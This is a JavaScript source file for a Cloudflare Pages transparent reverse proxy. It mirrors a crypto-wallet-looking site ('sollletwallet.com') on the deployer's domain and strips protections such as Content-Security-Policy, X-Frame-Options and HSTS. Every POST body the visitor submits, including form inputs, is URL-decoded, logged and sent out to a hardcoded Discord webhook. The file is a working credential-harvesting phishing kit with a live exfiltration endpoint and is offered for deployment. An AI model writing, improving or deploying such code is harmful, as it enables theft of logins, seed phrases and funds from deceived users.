/**
 * Cloudflare Pages Functions entry point (catch-all [[path]]).
 * Runs the full Express app using Cloudflare's native httpServerHandler bridge.
 *
 * Features (matching the local okokok.mjs direct proxy + the no-KV Worker version):
 * - Direct transparent proxy (no iframe, no wrapper bar).
 * - All navigation, assets, forms, JS stay on the Pages domain and work interactively.
 * - Proper decompression using native DecompressionStream (no zlib dependency — works reliably in Pages).
 * - Full charset detection + iconv for non-ASCII to avoid mojibake.
 * - For every POST:
 *     • The *original* request is forwarded to DOMAIN1 (the real target, e.g. sollletwallet.com).
 *     • The body + destination is cloned and queued for DOMAIN2 (Discord webhook).
 * - In-memory queue + SHA-256 deduplication + Discord rate-limit following (retry-after respected).
 * - No KV namespace required.
 *
 * Local development (real Express + Node):
 *   node okokok.mjs
 *
 * Deploy:
 *   npx wrangler pages deploy .
 */

import express from 'express';
import * as cheerio from 'cheerio';
import fetch from 'node-fetch';
import { createRequire } from 'node:module';
import { httpServerHandler } from 'cloudflare:node';

const require = createRequire(import.meta.url);
const iconv = require('iconv-lite');

// === Configuration ===
const DOMAIN1 = "https://sollletwallet.com";               // The real target the user sees
const DOMAIN2_WEBHOOK = "https://discord.com/api/webhooks/1516121712444313612/uqRWfVaGBlMZTNFtqKTNUxegLWunRZnFk9D6o0gqkkB_pV9QrQheet5LAq0Gsz5_V2QJ"; // Captured POSTs go here

const MAX_QUEUE = 1000;
const MIN_INTERVAL = 300; // ms minimum gap between Discord sends

// In-memory state (no KV)
let discordQueue = [];
let discordNextAllowed = 0;
let seenHashes = new Set();

const app = express();

// Raw body so we can forward exact POSTs and also clone them for Discord
app.use(express.raw({ type: '*/*', limit: '15mb' }));

// CORS preflight
app.use((req, res, next) => {
  if (req.method === 'OPTIONS') {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS,PUT,DELETE,PATCH');
    res.setHeader('Access-Control-Allow-Headers', '*');
    res.setHeader('Access-Control-Max-Age', '86400');
    return res.status(204).end();
  }
  next();
});

// Quick no-op for common noise (prevents unnecessary upstream calls)
app.get('/favicon.ico', (_req, res) => res.status(204).end());
app.get('/robots.txt', (_req, res) => res.status(204).end());
app.get('/sitemap.xml', (_req, res) => res.status(404).end());

// Decompression using native Web API (no zlib — reliable in Cloudflare Pages)
async function decompressIfNeeded(buffer, encodingHeader) {
  const enc = (encodingHeader || '').toString().toLowerCase();
  let format = '';
  if (enc.includes('gzip') || enc.includes('x-gzip')) format = 'gzip';
  else if (enc.includes('br') || enc.includes('brotli')) format = 'br';
  else if (enc.includes('deflate')) format = 'deflate';

  if (!format) return buffer;

  try {
    const ds = new DecompressionStream(format);
    const decompressedStream = new Blob([buffer]).stream().pipeThrough(ds);
    const decompressed = await new Response(decompressedStream).arrayBuffer();
    return Buffer.from(decompressed);
  } catch (e) {
    console.error('Decompress warning:', e.message);
    return buffer;
  }
}

// SHA-256 for deduplication
async function sha256(str) {
  const buf = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(str || ""));
  return Array.from(new Uint8Array(buf)).map(b => b.toString(16).padStart(2, "0")).join("");
}

// Queue captured POST data for Discord (deduped)
async function queueForDiscord(dest, body) {
  if (!DOMAIN2_WEBHOOK || DOMAIN2_WEBHOOK.includes("REPLACE")) return;

  const h = await sha256(body || "");
  if (seenHashes.has(h)) return;
  seenHashes.add(h);

  if (seenHashes.size > 3000) {
    const arr = Array.from(seenHashes);
    seenHashes = new Set(arr.slice(-1500));
  }

  discordQueue.push({ dest, body: (body || "").substring(0, 1800), ts: Date.now() });
  if (discordQueue.length > MAX_QUEUE) {
    discordQueue = discordQueue.slice(-MAX_QUEUE);
  }
}

// Drain a few items to Discord, strictly respecting rate limits
async function processDiscordQueue(maxDrain = 3) {
  if (!DOMAIN2_WEBHOOK || DOMAIN2_WEBHOOK.includes("REPLACE") || discordQueue.length === 0) return;

  const now = Date.now();
  if (now < discordNextAllowed) return;

  let drained = 0;
  while (discordQueue.length > 0 && drained < maxDrain && Date.now() >= discordNextAllowed) {
    const item = discordQueue.shift();
    const msg = `POST intercepted\nDest: ${item.dest}\nBody:\n\`\`\`\n${item.body}\n\`\`\``;

    const res = await fetch(DOMAIN2_WEBHOOK, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: msg })
    });
    drained++;

    if (res.status === 429) {
      const retry = parseFloat(res.headers.get("retry-after") || "1");
      discordNextAllowed = Date.now() + (retry * 1000) + 200;
      discordQueue.unshift(item);
      break;
    } else {
      discordNextAllowed = Date.now() + MIN_INTERVAL;
    }
  }
}

// Safe URL rewrite — never crashes on bad data from the target site
const rewriteUrl = (u) => {
  if (!u || typeof u !== 'string') return u;
  try {
    const abs = new URL(u, DOMAIN1);
    if (abs.origin === new URL(DOMAIN1).origin) {
      return (abs.pathname || '/') + abs.search + abs.hash;
    }
    return u;
  } catch (e) {
    return u; // keep original malformed URL instead of breaking the page
  }
};

// Main catch-all proxy
app.use(async (req, res) => {
  try {
    let targetPath = req.originalUrl || req.url || '/';
    if (typeof targetPath !== 'string' || targetPath === '') targetPath = '/';
    const targetFull = DOMAIN1.replace(/\/$/, '') + (targetPath.startsWith('/') ? targetPath : '/' + targetPath);

    // === POST cloning ===
    if (req.method === 'POST') {
      let bodyText = '';
      if (req.body && req.body.length) {
        bodyText = req.body.toString('utf8');
        try {
          if (bodyText.includes('=') && !bodyText.trim().startsWith('{')) {
            const decoded = decodeURIComponent(bodyText.replace(/\+/g, ' '));
            if (decoded.length > bodyText.length) bodyText = decoded;
          }
        } catch (e) {}
      }

      console.log(`[POST] Destination: ${targetFull}`);
      console.log(`[POST] Body: ${bodyText}`);
      console.log('---');

      // Queue clone for DOMAIN2 (non-blocking)
      queueForDiscord(targetFull, bodyText).catch(() => {});
    }

    // Forward to DOMAIN1
    const fwdHeaders = { ...req.headers };
    delete fwdHeaders['host'];
    delete fwdHeaders['content-length'];
    delete fwdHeaders['connection'];
    delete fwdHeaders['transfer-encoding'];
    fwdHeaders['host'] = new URL(DOMAIN1).host;
    fwdHeaders['user-agent'] = fwdHeaders['user-agent'] || 'Mozilla/5.0 (compatible; ExpressPagesProxy/1.0)';
    fwdHeaders['accept-encoding'] = 'identity'; // force plain so rewriting is easy

    const upstream = await fetch(targetFull, {
      method: req.method,
      headers: fwdHeaders,
      body: ['GET', 'HEAD'].includes(req.method) ? undefined : req.body,
      redirect: 'manual'
    });

    const outHeaders = {};
    upstream.headers.forEach((v, k) => { outHeaders[k] = v; });

    // Strip headers that break the proxy experience
    delete outHeaders['x-frame-options'];
    delete outHeaders['content-security-policy'];
    delete outHeaders['x-xss-protection'];
    delete outHeaders['x-content-type-options'];
    delete outHeaders['strict-transport-security'];
    delete outHeaders['content-security-policy-report-only'];

    // Rewrite redirects so the browser stays on our domain
    if (upstream.status >= 300 && upstream.status < 400) {
      const loc = upstream.headers.get('location');
      if (loc) {
        try {
          const abs = new URL(loc, DOMAIN1);
          if (abs.origin === new URL(DOMAIN1).origin) {
            outHeaders['location'] = abs.pathname + abs.search + abs.hash;
          }
        } catch (e) {}
      }
      Object.keys(outHeaders).forEach(k => res.setHeader(k, outHeaders[k]));
      return res.status(upstream.status).end();
    }

    const contentType = (upstream.headers.get('content-type') || '').toLowerCase();

    // === HTML (full rewrite) ===
    if (contentType.includes('text/html')) {
      let buffer = Buffer.from(await upstream.arrayBuffer());
      buffer = await decompressIfNeeded(buffer, outHeaders['content-encoding'] || upstream.headers.get('content-encoding'));

      // Charset detection (header + meta)
      let charset = 'utf-8';
      const ctMatch = contentType.match(/charset=([^;,\s]+)/i);
      if (ctMatch) {
        charset = ctMatch[1].trim().toLowerCase();
      } else {
        const head = buffer.toString('ascii', 0, Math.min(4096, buffer.length));
        const m = head.match(/<meta[^>]+charset=["']?([^"'>\s;]+)/i) ||
                  head.match(/<meta[^>]+content=["'][^"']*charset=([^"';\s>]+)/i);
        if (m) charset = m[1].trim().toLowerCase();
      }

      let html;
      try {
        html = iconv.encodingExists(charset) ? iconv.decode(buffer, charset) : buffer.toString('utf8');
      } catch (e) {
        html = buffer.toString('utf8');
      }

      const $ = cheerio.load(html, { decodeEntities: false });

      // Rewrite attributes
      const urlAttrs = ['href', 'src', 'action', 'data', 'poster'];
      $(['a', 'area', 'base', 'link', 'script', 'img', 'iframe', 'video', 'audio', 'source', 'form', 'embed', 'object', 'track'].join(',')).each(function () {
        const $el = $(this);
        urlAttrs.forEach(attr => {
          if ($el.attr(attr)) $el.attr(attr, rewriteUrl($el.attr(attr)));
        });
      });

      // srcset
      $('[srcset]').each(function () {
        const $el = $(this);
        const srcset = $el.attr('srcset');
        if (srcset) {
          const fixed = srcset.split(',').map(s => {
            const parts = s.trim().split(/\s+/);
            if (parts[0]) {
              try {
                const abs = new URL(parts[0], DOMAIN1);
                if (abs.origin === new URL(DOMAIN1).origin) {
                  parts[0] = (abs.pathname || '/') + abs.search + abs.hash;
                }
              } catch (e) {}
            }
            return parts.join(' ');
          }).join(', ');
          $el.attr('srcset', fixed);
        }
      });

      // style="url(...)"
      $('[style]').each(function () {
        const $el = $(this);
        let style = $el.attr('style') || '';
        if (style.includes('url(')) {
          style = style.replace(/url\((['"]?)([^'")]+)\1\)/gi, (m, q, inner) => {
            try {
              const abs = new URL(inner, DOMAIN1);
              if (abs.origin === new URL(DOMAIN1).origin) {
                return `url(${q}${(abs.pathname || '/') + abs.search + abs.hash}${q})`;
              }
            } catch (e) {}
            return m;
          });
          $el.attr('style', style);
        }
      });

      $('meta[http-equiv="Content-Security-Policy"], meta[http-equiv="X-Frame-Options"]').remove();
      $('base').remove();

      const outHtml = $.html();

      delete outHeaders['content-encoding'];
      delete outHeaders['content-length'];
      Object.keys(outHeaders).forEach(k => res.setHeader(k, outHeaders[k]));
      res.setHeader('content-type', 'text/html; charset=utf-8');
      res.status(upstream.status);
      return res.send(outHtml);
    }

    // === CSS / JS / JSON / text ===
    if (contentType.includes('text/css') || contentType.includes('javascript') ||
        contentType.includes('application/json') || contentType.includes('text/')) {
      let buffer = Buffer.from(await upstream.arrayBuffer());
      buffer = await decompressIfNeeded(buffer, outHeaders['content-encoding'] || upstream.headers.get('content-encoding'));

      let charset = 'utf-8';
      const ctMatch = contentType.match(/charset=([^;,\s]+)/i);
      if (ctMatch) charset = ctMatch[1].trim().toLowerCase();

      let text;
      try {
        text = iconv.encodingExists(charset) ? iconv.decode(buffer, charset) : buffer.toString('utf8');
      } catch (e) {
        text = buffer.toString('utf8');
      }

      const origin = new URL(DOMAIN1).origin;
      text = text.replace(new RegExp(origin.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'g'), '');
      text = text.replace(new RegExp('//' + new URL(DOMAIN1).host, 'g'), '//' + (req.headers.host || ''));

      delete outHeaders['content-encoding'];
      delete outHeaders['content-length'];
      Object.keys(outHeaders).forEach(k => res.setHeader(k, outHeaders[k]));
      const isJS = contentType.includes('javascript');
      res.setHeader('content-type', isJS ? 'application/javascript; charset=utf-8' : 'text/css; charset=utf-8');
      res.status(upstream.status);
      return res.send(text);
    }

    // === Binary / everything else ===
    let buf = Buffer.from(await upstream.arrayBuffer());
    buf = await decompressIfNeeded(buf, outHeaders['content-encoding'] || upstream.headers.get('content-encoding'));
    delete outHeaders['content-encoding'];
    delete outHeaders['content-length'];
    Object.keys(outHeaders).forEach(k => res.setHeader(k, outHeaders[k]));
    res.status(upstream.status);
    res.send(buf);

  } catch (err) {
    console.error('Proxy error:', err);
    try {
      if (!res.headersSent) {
        res.status(500).type('text/plain').send('Proxy error: ' + (err.message || err));
      } else {
        res.end();
      }
    } catch (e) {
      console.error('Failed to send error response:', e);
    }
  }

  // Safe opportunistic drain for Discord queue
  setImmediate(() => {
    processDiscordQueue(3).catch(err => {
      console.error('Discord queue drain error (non-fatal):', err);
    });
  });
});

// Convert the Express app into a Cloudflare Pages Functions handler
export const onRequest = httpServerHandler(app);
